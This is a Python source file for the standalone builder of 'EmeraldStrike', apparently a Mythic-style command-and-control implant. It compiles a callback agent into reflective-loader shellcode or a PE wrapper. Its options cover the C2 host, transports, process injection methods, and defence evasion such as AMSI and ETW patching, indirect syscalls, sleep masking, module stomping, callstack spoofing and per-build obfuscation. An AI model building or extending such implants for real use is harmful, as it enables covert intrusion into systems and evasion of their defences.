"""EmeraldStrike standalone builder CLI.

Builds payloads without a Mythic server, using the SAME renderer as the
Mythic builder (esbuild.py): operators build from a plain checkout with
just a cross-clang/nasm toolchain.

Flow: parse args -> esbuild.Config -> esbuild.render_config -> write the
rendered include/config.h (backing up the existing one to config.h.bak and
restoring it after the build - the tree is never permanently modified) ->
make dll-x64 DEFINES=... -> compile the RDI bootstrap (clang + nasm, linked
with scripts/linker_rdi.ld at image base 0) -> esbuild.assemble_rdi ->
emeraldstrike.bin (or a zero-RWX PE wrapper for exe/dll). Prints the output
path and SHA256.
"""

import argparse
import base64
import hashlib
import secrets
import shutil
import subprocess
import sys
from pathlib import Path

from jinja2 import Environment, FileSystemLoader
from pydantic import BaseModel

from esbuild import (COMMANDS, Config, EvasionFlags, assemble_rdi,
                     build_wrapper_c, render_config)

AGENT_CODE = Path(__file__).resolve().parent.parent / "agent_code"

# --execution-method maps onto the agent's injection_technique enum
# (reserved for future injection methods):
#   CreateRemoteThread -> crt  (CreateRemoteThread)
#   ApcQueue          -> apc  (Early Bird APC)
#   CreateFibre       -> custom (reserved; stamps the custom technique define)
EXECUTION_METHODS: "list[str]" = ["CreateRemoteThread", "CreateFibre", "ApcQueue"]
EXECUTION_METHOD_MAP = {
    "CreateRemoteThread": "crt",
    "ApcQueue": "apc",
    "CreateFibre": "custom",
}

CC = "clang"
NASM = "nasm"
OBJCOPY = "objcopy"
DLL_CC = "x86_64-w64-mingw32-gcc"


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="EmeraldStrike standalone builder",
        epilog=(
            "--execution-method maps to the agent's injection_technique: "
            + ", ".join(f"{k}->{v}" for k, v in EXECUTION_METHOD_MAP.items())
            + " (reserved for future injection methods). --sleep-time (ms)"
              " maps to the agent's callback interval."
        ),
    )
    p.add_argument("-e", "--execution-method", default="CreateRemoteThread",
                   choices=EXECUTION_METHODS, help="Injection execution method")
    p.add_argument("--sleep-time", default=10000, type=int,
                   help="Initial sleep time in ms (agent callback interval)")
    p.add_argument("--host", required=True, help="C2 callback host")
    p.add_argument("--port", type=int, default=80, help="C2 callback port")
    p.add_argument("--uuid", required=True, help="36-char payload UUID")
    p.add_argument("--aes-key", default=None,
                   help="base64 32-byte AESPSK; default zero-key (mythic_encrypts at profile)")
    p.add_argument("-c", "--commands", nargs="*", default=list(COMMANDS.keys()),
                   help="Commands to compile in (default: all registered commands)")
    p.add_argument("--transport", choices=["http", "smb", "azure_blob"], default="http")
    p.add_argument("--output", choices=["bin", "exe", "dll"], default="bin")
    p.add_argument("--debug", action="store_true", help="Include debug output")
    p.add_argument("--post-uri", default="data", help="HTTP POST URI")
    p.add_argument("--get-uri", default="index", help="HTTP GET URI")
    p.add_argument("--user-agent", default="Mozilla/5.0", help="HTTP User-Agent header")
    p.add_argument("--proxy-host", default="", help="Proxy host")
    p.add_argument("--proxy-port", type=int, default=8080)
    p.add_argument("--proxy-user", default="")
    p.add_argument("--proxy-pass", default="")
    p.add_argument("--pipename", default="", help="SMB pipe name (smb transport)")
    p.add_argument("--azure-endpoint", default="",
                   help="Azure blob endpoint host (azure_blob transport)")
    p.add_argument("--azure-container", default="",
                   help="Azure blob container name (azure_blob transport)")
    p.add_argument("--azure-sas", default="",
                   help="Container-scoped SAS query string (azure_blob transport)")
    p.add_argument("--injection-technique",
                   choices=["crt", "apc", "section", "cascade", "custom"],
                   default=None,
                   help="Override the injection technique directly "
                        "(defaults to the --execution-method mapping)")
    # evasion toggles (defaults mirror the esbuild.EvasionFlags / Mythic defaults)
    p.add_argument("--amsi", action=argparse.BooleanOptionalAction, default=True,
                   help="Patch AMSI at agent init (default: enabled)")
    p.add_argument("--etw", action=argparse.BooleanOptionalAction, default=True,
                   help="Patch ETW at agent init (default: enabled)")
    p.add_argument("--cleanup", action=argparse.BooleanOptionalAction, default=True,
                   help="Free the initial shellcode allocation after load (default: enabled)")
    p.add_argument("--indirect-syscalls", action=argparse.BooleanOptionalAction,
                   default=True, help="HellsHall indirect syscalls (default: enabled)")
    p.add_argument("--beacon-gate", action=argparse.BooleanOptionalAction, default=True,
                   help="Beacon Gate (requires UDRL mask; default: enabled)")
    p.add_argument("--sleep-mask", choices=["none", "default", "ekko", "udrl"],
                   default="default", help="Sleep mask engine (default: heap-XOR default)")
    p.add_argument("--sleepmask-coff", default="",
                   help="Path to a sleepmask COFF (.o) to embed; required for --sleep-mask udrl")
    p.add_argument("--module-stomp", default=False, action="store_true",
                   help="Module stomping (x64)")
    p.add_argument("--callstack-spoof", choices=["none", "wmi", "rpc", "custom"],
                   default="none", help="Callstack spoofing mode")
    p.add_argument("--http-library", choices=["wininet", "winhttp"], default="wininet")
    p.add_argument("--obf-xk", type=int, default=None, help="OBF_XK (default: random per build)")
    p.add_argument("--obf-xm", type=int, default=None, help="OBF_XM (default: random per build)")
    p.add_argument("--obf-salt", type=int, default=None, help="OBF_SALT (default: random per build)")
    return p.parse_args()


def build_config(args: argparse.Namespace) -> Config:
    aes_key = b"\x00" * 32
    if args.aes_key:
        raw = base64.b64decode(args.aes_key)
        aes_key = raw[:32].ljust(32, b"\x00")
    technique = (args.injection_technique
                 or EXECUTION_METHOD_MAP[args.execution_method])
    sleepmask_coff_define = ""
    if args.sleepmask_coff:
        coff = Path(args.sleepmask_coff).read_bytes()
        coff_hex = ", ".join(f"0x{b:02x}" for b in coff)
        sleepmask_coff_define = (
            f"#define SLEEPMASK_COFF_SIZE {len(coff)}\n"
            f"static const unsigned char SLEEPMASK_COFF[{len(coff)}] = {{{coff_hex}}};"
        )
    elif args.sleep_mask == "udrl":
        raise SystemExit("--sleep-mask udrl requires --sleepmask-coff <file.o>")
    return Config(
        uuid=args.uuid,
        aes_key=aes_key,
        host=args.host,
        port=args.port,
        use_ssl="https" in args.host,
        user_agent=args.user_agent,
        get_uri=args.get_uri,
        post_uri=args.post_uri,
        proxy_host=args.proxy_host,
        proxy_port=args.proxy_port,
        proxy_user=args.proxy_user,
        proxy_pass=args.proxy_pass,
        smb_pipename=args.pipename,
        azure_endpoint=args.azure_endpoint,
        azure_container=args.azure_container,
        azure_sas=args.azure_sas,
        interval_s=max(1, args.sleep_time // 1000),
        transport=args.transport,
        commands=[c.lower() for c in args.commands],
        injection_technique=technique,
        sleep_mask=args.sleep_mask,
        sleepmask_coff_define=sleepmask_coff_define,
        evasion=EvasionFlags(
            amsi=args.amsi,
            etw=args.etw,
            cleanup=args.cleanup,
            indirect_syscalls=args.indirect_syscalls,
            beacon_gate=args.beacon_gate,
            module_stomp=args.module_stomp,
            spoof_mode=args.callstack_spoof,
            http_library=args.http_library,
        ),
        debug=args.debug,
        obf_xk=args.obf_xk,
        obf_xm=args.obf_xm,
        obf_salt=args.obf_salt,
    )


def run(cmd, cwd=None, timeout=600):
    print("+", " ".join(str(c) for c in cmd), flush=True)
    try:
        proc = subprocess.run([str(c) for c in cmd], cwd=cwd, capture_output=True,
                              timeout=timeout)
    except FileNotFoundError:
        raise SystemExit(
            f"required tool not found on PATH: {cmd[0]} "
            f"(this CLI needs the Linux cross toolchain: make, clang, nasm, "
            f"objcopy, x86_64-w64-mingw32-gcc)")
    if proc.returncode != 0:
        sys.stderr.write(proc.stdout.decode(errors="replace"))
        sys.stderr.write(proc.stderr.decode(errors="replace"))
        raise SystemExit(f"command failed ({proc.returncode}): {cmd[0]}")
    return proc


def sysroot_flags():
    for candidate in ["/usr/x86_64-w64-mingw32", "/usr/i686-w64-mingw32",
                      "C:/msys64/mingw64", "C:/msys64/mingw32"]:
        if Path(candidate).is_dir():
            return [f"--sysroot={candidate}"]
    return []


def compile_rdi_bootstrap(agent_code: Path) -> bytes:
    """Compile src/loader/rdi_main.cc + rdi_entry.asm into the stage-0 PIC
    bootstrap (.text dump of an image-base-0 link via linker_rdi.ld)."""
    src = agent_code / "src" / "loader" / "rdi_main.cc"
    asm = agent_code / "src" / "loader" / "rdi_entry.asm"
    for f in (src, asm):
        if not f.exists():
            raise SystemExit(f"missing RDI bootstrap source: {f}")
    obj_dir = agent_code / "bin" / "obj"
    obj_dir.mkdir(parents=True, exist_ok=True)
    obj_main = obj_dir / "rdi_main.x64.obj"
    obj_entry = obj_dir / "rdi_entry.x64.obj"
    exe = obj_dir / "emeraldstrike.rdi.x64.exe"
    bin_out = agent_code / "bin" / "emeraldstrike.rdi.x64.bin"

    # NO -masm=intel here: rdi_main.cc carries AT&T inline asm (movq %%gs:0x60)
    # that fails to assemble under intel dialect - the v1-arc trap. The
    # canonical bootstrap build is `make rdi-x64` (same flag set); this CLI
    # path must stay identical to it.
    run([CC, "-target", "x86_64-w64-mingw32", src, "-o", obj_main, "-c",
         "-Os", "-nostdlib", "-fno-exceptions", "-fno-stack-protector",
         "-fpack-struct=8", "-mno-sse", "-std=c++20",
         "-fno-asynchronous-unwind-tables", "-fno-ident", "-fno-builtin",
         "-s", "-w", "-fno-function-sections", "-fno-zero-initialized-in-bss",
         "-fms-extensions", "-fno-jump-tables",
         f"-I{agent_code / 'include'}"] + sysroot_flags(),
        cwd=agent_code, timeout=120)

    run([NASM, "-f", "win64", asm, "-o", obj_entry],
        cwd=agent_code, timeout=60)

    run([CC, "-target", "x86_64-w64-mingw32", obj_main, obj_entry, "-o", exe,
         "-nostdlib",
         "-Wl,-Tscripts/linker_rdi.ld,--image-base,0,-e,_rdi_entry,-s"]
        + sysroot_flags(),
        cwd=agent_code, timeout=120)

    run([OBJCOPY, "--dump-section", f".text={bin_out}", exe],
        cwd=agent_code, timeout=60)

    data = bin_out.read_bytes()
    if len(data) < 256:
        raise SystemExit(f"RDI bootstrap too small ({len(data)} bytes), refusing")
    return data


def wrap_in_pe(shellcode: bytes, output_type: str, out_path: Path, debug: bool):
    """Compile the zero-RWX wrapper (source from esbuild.build_wrapper_c)."""
    src_path = out_path.parent / "wrapper_loader.c"
    src_path.write_text(build_wrapper_c(shellcode, output_type), encoding="utf-8")
    cmd = [DLL_CC, src_path, "-o", out_path, "-s", "-Os", "-w",
           "-nostdlib", "-fno-ident", "-fno-asynchronous-unwind-tables",
           "-fno-builtin", "-fcf-protection=none",
           "-Wl,--strip-all,--no-insert-timestamp"]
    if output_type == "dll":
        cmd += ["-lkernel32", "-shared"]
    else:
        cmd += ["-Wl,-e,mainCRTStartup"]
        if not debug:
            cmd.append("-mwindows")
    run(cmd, timeout=120)


def main() -> None:
    args = parse_args()
    cfg = build_config(args)

    # jinja2 environment used for the render (same loader as esbuild)
    env = Environment(loader=FileSystemLoader(str(AGENT_CODE / "templates")))
    _ = env.get_template("config.h.j2")   # sanity: template present
    rendered = render_config(cfg)

    config_h = AGENT_CODE / "include" / "config.h"
    backup = AGENT_CODE / "include" / "config.h.bak"
    had_config = config_h.exists()
    if had_config:
        shutil.copy2(config_h, backup)
    try:
        config_h.write_text(rendered, encoding="utf-8")
        print(f"rendered config.h: {len(rendered)} bytes, "
              f"{len(cfg.commands)} commands, transport {cfg.transport}")

        # per-build randomization (OBF keys), same scheme as the Mythic builder
        obf_xk = args.obf_xk if args.obf_xk is not None else secrets.randbelow(254) + 1
        obf_xm = args.obf_xm if args.obf_xm is not None else secrets.randbelow(127) * 2 + 1
        obf_salt = args.obf_salt if args.obf_salt is not None else secrets.randbits(32) or 0xB16B00B5
        defines = f"-DOBF_XK=0x{obf_xk:02x} -DOBF_XM=0x{obf_xm:02x} -DOBF_SALT=0x{obf_salt:08x}"
        if args.debug:
            defines = f"-DDEBUG {defines}"

        run(["make", "dll-x64", f"DEFINES={defines}"],
            cwd=AGENT_CODE, timeout=900)

        dll_path = AGENT_CODE / "bin" / "emeraldstrike.x64.dll"
        if not dll_path.exists():
            raise SystemExit(f"make produced no DLL at {dll_path}")
        dll_bytes = dll_path.read_bytes()

        bootstrap = compile_rdi_bootstrap(AGENT_CODE)
        print(f"RDI bootstrap: {len(bootstrap)} bytes; DLL: {len(dll_bytes)} bytes")

        blob = assemble_rdi(bootstrap, dll_bytes)

        out_dir = Path.cwd()
        if args.output == "bin":
            out_path = out_dir / "emeraldstrike.bin"
            out_path.write_bytes(blob)
        else:
            out_path = out_dir / f"emeraldstrike.{args.output}"
            wrap_in_pe(blob, args.output, out_path, args.debug)
    finally:
        # NEVER modify the tree's config.h permanently
        if had_config:
            shutil.copy2(backup, config_h)
            backup.unlink()
        else:
            config_h.unlink(missing_ok=True)

    sha = hashlib.sha256(out_path.read_bytes()).hexdigest()
    print(f"output: {out_path}")
    print(f"sha256: {sha}")


if __name__ == "__main__":
    main()